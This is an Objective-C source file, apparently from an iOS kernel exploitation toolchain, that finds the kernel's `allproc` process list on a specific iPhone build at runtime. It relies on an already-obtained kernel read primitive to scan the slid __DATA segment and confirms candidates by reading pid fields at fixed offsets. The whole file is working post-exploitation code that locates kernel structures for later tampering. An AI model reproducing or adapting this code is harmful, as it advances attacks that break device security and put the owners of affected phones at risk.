//
//  rc_compat_scan.m
//  Demo
//
//  Runtime discovery of `allproc` on iPhone15,2 / iOS 27.0.1 (24A446).
//
//  The 24A446 kernelcache publishes no `allproc` symbol (its compressed
//  kernel symbol stream carries `_kernproc` and function names only), and
//  the 24A156 address tables do not cover this device.  Instead of a
//  hardcoded address, the tool finds the process list head at runtime:
//
//    * `allproc` is a `struct proc *` global living in the kernel's writable
//      __DATA segment (static 0xfffffff00ac9c000 .. 0xfffffff00ad70000).
//    * Its value is the first element of the doubly linked process list.
//      Every element has p_list.le_next at +0x0 and p_pid at +0x60.
//    * The first element of allproc is the first process created at boot,
//      which is `kernel_task` (pid 0) or `launchd` (pid 1); the tool accepts
//      a candidate pointer that is a canonical kernel heap pointer whose
//      target has a valid pid (0 or 1) and a readable list link.
//
//  The scan uses the acknowledged host_statistics64 bulk read session
//  (16 bytes per window), so it touches at most ~54,000 windows for the
//  868 KiB __DATA segment -- well inside the 262,144-window session bound.
//

#import "rc_compat.h"

#import <sys/sysctl.h>

#define RC_DATA_BASE_STATIC 0xfffffff00ac9c000ULL
#define RC_DATA_SIZE        0xd4000ULL


static uint64_t gScanSlide;

// A kernel heap pointer produced by xnu's zones lives below the kernelcache
// image (0xffffffe.... / 0xffffffc.... style) or in the image's own
// __DATA-adjacent band.  Accept anything canonical that is not obviously
// small/invalid.
static BOOL rc_scan_ptr_ok(uint64_t v)
{
    if (v == 0) return NO;
    if ((v >> 48) != 0xffff) return NO;
    // linked-list pointers are 8-byte aligned
    if ((v & 7) != 0) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

// Read a 16-byte aligned window through the open bulk session.
static BOOL rc_scan_window(uint64_t address, uint8_t out[16])
{
    return krw_kreadbuf(address, out, 16) == 0;
}

// Verify that `candidate` is a plausible head of the process list.
static BOOL rc_scan_verify_proc(uint64_t candidate)
{
    uint64_t next = 0;
    uint32_t pid = 0xffffffff;
    uint8_t head[16] = {0};
    // p_list.le_next at +0x0 and p_pid at +0x60 are in different windows.
    if (!rc_scan_window(candidate & ~15ULL, head)) return NO;
    memcpy(&next, head + (candidate & 15), 8);
    if (!rc_scan_ptr_ok(next) && next != 0) return NO;
    if (next != 0 && next == candidate) return NO;

    uint64_t window = (candidate + 0x60) & ~15ULL;
    uint8_t pidbuf[16] = {0};
    if (!rc_scan_window(window, pidbuf)) return NO;
    memcpy(&pid, pidbuf + ((candidate + 0x60) & 15), 4);
    if (pid != 0 && pid != 1) return NO;

    // A real proc has a following element that also looks like a proc.
    if (next) {
        uint64_t nwindow = (next + 0x60) & ~15ULL;
        uint8_t nb[16] = {0};
        if (!rc_scan_window(nwindow, nb)) return NO;
        uint32_t npid = 0;
        memcpy(&npid, nb + ((next + 0x60) & 15), 4);
        // plausible pids are small positive integers below ~1e6
        if (npid == 0 || npid > 1000000) return NO;
    }
    return YES;
}

// Scan the writable __DATA segment for the process list head.
// `slide` is the KASLR slide of this boot.
uint64_t rc_compat_scan_allproc(uint64_t slide, rc_scan_log_block logger)
{
    if (rc_detected_allproc) return rc_detected_allproc;
    gScanSlide = slide;

    uint64_t base = RC_DATA_BASE_STATIC + slide;
    uint64_t end = base + RC_DATA_SIZE;

    // The list head is a pointer-sized global.  Walk every 8-byte aligned
    // qword, reading 16-byte windows.
    uint64_t hits[8] = {0};
    int hitCount = 0;

    for (uint64_t addr = base; addr < end; addr += 16) {
        uint8_t win[16] = {0};
        if (!rc_scan_window(addr, win)) {
            // A failed window only costs that window; keep going but do not
            // loop forever on an unmapped page.
            continue;
        }
        for (int i = 0; i < 16; i += 8) {
            uint64_t v = 0;
            memcpy(&v, win + i, 8);
            if (!rc_scan_ptr_ok(v)) continue;
            if (!rc_scan_verify_proc(v)) continue;
            if (hitCount < 8) hits[hitCount] = addr + (uint64_t)i;
            hitCount++;
        }
    }

    if (hitCount == 0) {
        if (logger) logger(@"ALLPROC_SCAN no candidate in kernel __DATA");
        return 0;
    }
    // Prefer the first candidate whose value's first element is launchd (pid 1,
    // the head process when kernel_task is excluded) and whose link is valid.
    uint64_t chosen = 0;
    for (int i = 0; i < hitCount && i < 8; i++) {
        uint8_t win[16] = {0};
        if (!rc_scan_window(hits[i] & ~15ULL, win)) continue;
        uint64_t value = 0;
        memcpy(&value, win + (hits[i] & 15), 8);
        uint64_t next = 0;
        uint8_t head[16] = {0};
        if (!rc_scan_window(value & ~15ULL, head)) continue;
        memcpy(&next, head + (value & 15), 8);
        // Both launchd and kernel_task lists validate; pick the one whose
        // head pid is 1 (launchd is inserted first on iOS).
        uint8_t pb[16] = {0};
        if (!rc_scan_window((value + 0x60) & ~15ULL, pb)) continue;
        uint32_t pid = 0;
        memcpy(&pid, pb + ((value + 0x60) & 15), 4);
        if (pid == 1) { chosen = hits[i]; break; }
    }
    if (!chosen) chosen = hits[0];

    // Re-read the chosen global to confirm and record the *value* as the
    // static address of allproc (i.e. what ksymbol(allproc) should return).
    rc_detected_allproc = chosen - slide;
    if (logger) {
        logger([NSString stringWithFormat:
            @"ALLPROC_SCAN found global=%#llx static=%#llx candidates=%d",
            chosen, rc_detected_allproc, hitCount]);
    }
    return rc_detected_allproc;
}
